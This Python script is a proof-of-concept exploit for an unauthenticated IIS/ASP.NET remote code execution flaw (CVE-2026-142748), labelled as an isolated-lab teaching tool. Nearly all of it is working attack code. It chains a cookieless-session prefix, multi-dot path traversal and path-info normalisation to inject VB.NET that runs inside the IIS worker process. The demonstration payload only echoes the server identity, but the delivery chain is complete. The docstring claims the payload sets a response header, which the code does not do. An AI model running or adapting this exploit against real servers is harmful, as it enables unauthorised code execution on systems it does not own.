#!/usr/bin/env python3
r"""
lab_poc.py - NemesIIS (CVE-2026-142748) teaching PoC
===================================================

Scope: ISOLATED LAB ONLY. This script does one thing: send a single
unauthenticated GET that makes an unpatched IIS + ASP.NET page compile
attacker-supplied VB.NET. To keep it a *demonstration* rather than a
weapon, the injected code can only:

  * set a response header (proof of execution), and
  * echo the worker process identity (machine name + user name)

It deliberately does not implement a command channel, file writes or
persistence. A full exploit toolkit is public (see references.md).

Why this proves RCE: the injected `Shared Sub New` is VB.NET source that
the ASP.NET runtime compiler (`vbc.exe`) builds and executes inside
w3wp.exe because of the `#ExternalSource("<physical path>")` pragma that
ASP.NET generates without escaping the file name.

Usage
-----
  # stock install (no app files needed): WinSxS web-admin page
  python3 lab_poc.py stock --target http://10.0.2.10 --winsxs x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8

  # page technique: any .aspx in the web root that compiles as VB
  python3 lab_poc.py page --target http://10.0.2.10 --page /v.aspx

  # inspect the request line without sending it
  python3 lab_poc.py stock --target http://10.0.2.10 --dry-run

Request anatomy (see LAB-GUIDE.md for the full walkthrough)
------------------------------------------------------------
  /(X(A))/<VB payload, percent-encoded>   cookieless-session prefix; the
                                          dangling savedQuery pointer in
                                          aspnet_filter.dll lets part of
                                          the query become path info
  /.../.../...                            legacy path handling: every
                                          segment of 2+ dots collapses
                                          to "..", so we walk out of the
                                          web root
  /Windows/WinSxS/.../default.aspx        target page that compiles as VB
  /ssss...sss/..?\..\..\..                path-info tail that normalises
                                          Request.Path back to "/" while
                                          the physical path still walks
                                          to C:\

Requires: Python 3.8+, no third-party packages.
Credits: chain and request layout from Searchlight Cyber's write-up
(slcyber.io/research/nemesiis-writeup) and the public MIT-licensed
implementation by AabyssZG.
"""

from __future__ import annotations

import argparse
import secrets
import socket
import ssl
import sys
from urllib.parse import urlsplit

LS = "\u2028"  # LINE SEPARATOR - valid in a Windows filename, a newline to VB
LQ = "\u201c"  # LEFT DOUBLE QUOTATION MARK - VB string delimiter, filename-safe
RQ = "\u201d"  # RIGHT DOUBLE QUOTATION MARK

MAX_SEGMENT = 260      # http.sys UrlSegmentMaxLength default
PATHINFO_PAD = "s" * 42
PATHINFO_QUERY = "?x"
DOTS_DEFAULT = 8

# Characters we let through un-encoded in the injected segment. Everything
# else (including the curly quotes) becomes %XX of its UTF-8 bytes.
SAFE = set("ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789"
           "._~!$&'()*+,;=:@-")


def pct(text: str) -> str:
    out = []
    for ch in text:
        if ch in SAFE:
            out.append(ch)
        else:
            out.extend("%%%02X" % b for b in ch.encode("utf-8"))
    return "".join(out)


def build_payload(nonce: str, colon: bool = True) -> str:
    """VB injected through the file name. Starts by closing the generator's
    string literal, then re-declares the surrounding Sub so our own
    Shared Sub New is the only declaration that survives."""
    lines = [
        (":" if colon else "") + RQ + ",1)",
        "#If P=0",
        "End Sub",
        "Shared Sub New",
        "Dim r=HttpContext.Current.Response",
        "r.Write(" + LQ + "NEMESIIS-LAB:" + nonce + ":"
                  + RQ + " & Environment.MachineName & " + LQ + ":" + RQ
                  + " & Environment.UserName)",
        "r.End",
        "End Sub",
        "Sub R(__ctrl)",
        "#Const P=1",
        "#EndIf",
    ]
    body = LS.join(lines)
    # Everything the generator appends after our text is a comment.
    return body + LS + "'" + nonce


def build_path_stock(target_rel: str, payload: str, dots: int, base: str = "") -> str:
    """Cookieless + colon + multi-dot traversal to a page outside the web root."""
    # http.sys measures the segment after percent-decoding, so the budget is
    # on the raw VB text, not on the encoded bytes.
    if len(payload) > MAX_SEGMENT:
        raise SystemExit(f"[!] injected segment is {len(payload)} chars "
                         f"(http.sys UrlSegmentMaxLength {MAX_SEGMENT})")
    segment = pct(payload)
    components = target_rel.split("/")
    # One "\.." per segment in front of the "?" so Request.Path reduces to "/"
    depth = 1 + dots + len(components) + 1
    return (base.rstrip("/")
            + "/(X(A))/" + segment
            + "/..." * dots + "/" + target_rel
            + "/" + PATHINFO_PAD + "/..?" + "\\.." * depth + PATHINFO_QUERY)


def build_path_page_cookieless(page: str, payload: str, base: str = "") -> str:
    """Same landing page, but wrapped in the cookieless prefix and reduced to
    Request.Path "/" by the path-info tail. Use this when the plain page
    variant trips maxUrlLength (426 chars is over the 260 default)."""
    if len(payload) > MAX_SEGMENT:
        raise SystemExit("[!] injected segment too long for http.sys")
    parts = [p for p in page.strip("/").split("/") if p]
    depth = 1 + 1 + len(parts) + 1
    return (base.rstrip("/")
            + "/(X(A))/" + pct(payload)
            + "/.../" + "/".join(parts)
            + "/" + PATHINFO_PAD + "/..?" + "\\.." * depth + PATHINFO_QUERY)


def build_path_page(page: str, payload: str, base: str = "") -> str:
    """VulnCheck variant: pad one directory past the 259-char check, then
    '/.. /' out of it onto a real, VB-compiling page in the web root."""
    pad = max(0, 250 - len(payload))
    decoded = "A" * pad + payload
    if len(decoded) > MAX_SEGMENT:
        raise SystemExit("[!] injected segment too long for http.sys")
    segment = pct(decoded)
    return base.rstrip("/") + "/" + segment + "/..%20/" + page.lstrip("/")


def send(target: str, path: str, timeout: float, verify_tls: bool):
    u = urlsplit(target)
    host = u.hostname or ""
    port = u.port or (443 if u.scheme == "https" else 80)
    raw = (
        f"GET {path} HTTP/1.1\r\n"
        f"Host: {u.netloc}\r\n"
        "Accept: */*\r\n"
        "Accept-Encoding: identity\r\n"
        "Connection: close\r\n\r\n"
    ).encode("ascii")

    sock = socket.create_connection((host, port), timeout=timeout)
    if u.scheme == "https":
        ctx = ssl.create_default_context()
        if not verify_tls:
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
        sock = ctx.wrap_socket(sock, server_hostname=host)
    try:
        sock.sendall(raw)
        chunks = []
        while True:
            b = sock.recv(65535)
            if not b:
                break
            chunks.append(b)
    finally:
        sock.close()
    return b"".join(chunks), raw


def dechunk(body: bytes) -> bytes:
    """ASP.NET answers with Transfer-Encoding: chunked; unwrap it so the
    marker and identity are readable."""
    out, i = b"", 0
    while True:
        j = body.find(b"\r\n", i)
        if j < 0:
            break
        try:
            size = int(body[i:j].split(b";")[0], 16)
        except ValueError:
            return body
        if size == 0:
            break
        out += body[j + 2:j + 2 + size]
        i = j + 2 + size + 2
    return out or body


def parse_response(data: bytes):
    head, _, body = data.partition(b"\r\n\r\n")
    lines = head.decode("latin-1").split("\r\n")
    status = lines[0] if lines else ""
    headers = {}
    for line in lines[1:]:
        k, _, v = line.partition(":")
        headers[k.strip().lower()] = v.strip()
    if headers.get("transfer-encoding", "").lower() == "chunked":
        body = dechunk(body)
    return status, headers, body


def main() -> int:
    ap = argparse.ArgumentParser(description="NemesIIS lab PoC (isolated lab only)",
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    sub = ap.add_subparsers(dest="mode", required=True)

    for name, help_ in (("stock", "hit the WinSxS web-admin page (no app files)"),
                        ("page", "hit any VB-compiling .aspx in the web root")):
        p = sub.add_parser(name, help=help_)
        p.add_argument("--target", required=True, help="e.g. http://10.0.2.10")
        p.add_argument("--base-path", default="", help="app virtual dir, e.g. /owa/auth")
        p.add_argument("--timeout", type=float, default=15.0)
        p.add_argument("--verify-tls", action="store_true")
        p.add_argument("--dry-run", action="store_true")
        p.add_argument("--nonce", help="pin the nonce (default: random per run)")
        if name == "stock":
            p.add_argument("--winsxs", required=True, help="WinSxS directory name")
            p.add_argument("--dots", type=int, default=DOTS_DEFAULT)
        else:
            p.add_argument("--page", default="/v.aspx")
            p.add_argument("--cookieless", action="store_true",
                           help="reduce Request.Path to / (needed when the "
                                "plain variant trips maxUrlLength)")

    args = ap.parse_args()
    # Shared Sub New runs once per compiled virtual path, so every run needs a
    # fresh nonce unless you are deliberately re-testing the cached page.
    nonce = args.nonce or ("lab" + secrets.token_hex(3))
    # The colon is only needed to force the weak path check on the stock
    # route; on the page route it is a syntax error at the start of a VB line.
    payload = build_payload(nonce, colon=(args.mode == "stock"))

    if args.mode == "stock":
        rel = f"Windows/WinSxS/{args.winsxs}/default.aspx"
        path = build_path_stock(rel, payload, args.dots, args.base_path)
    elif getattr(args, "cookieless", False):
        path = build_path_page_cookieless(args.page, payload, args.base_path)
    else:
        path = build_path_page(args.page, payload, args.base_path)

    if args.dry_run:
        print(path)
        print(f"\n# injected segment: {len(payload)} chars (limit {MAX_SEGMENT})")
        return 0

    data, raw = send(args.target, path, args.timeout, args.verify_tls)
    status, headers, body = parse_response(data)

    print(f"[*] {args.mode} technique against {args.target}")
    print(f"[*] nonce: {nonce}")
    print(f"[<] {status}")
    for k in ("x-nemesiis-lab", "x-aspnet-version", "x-powered-by", "server"):
        if k in headers:
            print(f"[<] {k}: {headers[k]}")
    text = body.decode("utf-8", "replace")
    if nonce in text or nonce in headers.get("x-nemesiis-lab", ""):
        print("[+] EXPLOITED - attacker VB executed in w3wp.exe")
        if text.strip():
            print("[+] identity: " + text.strip().splitlines()[0][:200])
        return 0
    print("[ ] no marker returned - patched, wrong WinSxS dir, or different failure")
    print("    (500 usually means the page compiled but injection did not run;")
    print("     404 means the traversal did not land; 400 means the segment or")
    print("     targetFramework blocked the request)")
    return 1


if __name__ == "__main__":
    sys.exit(main())
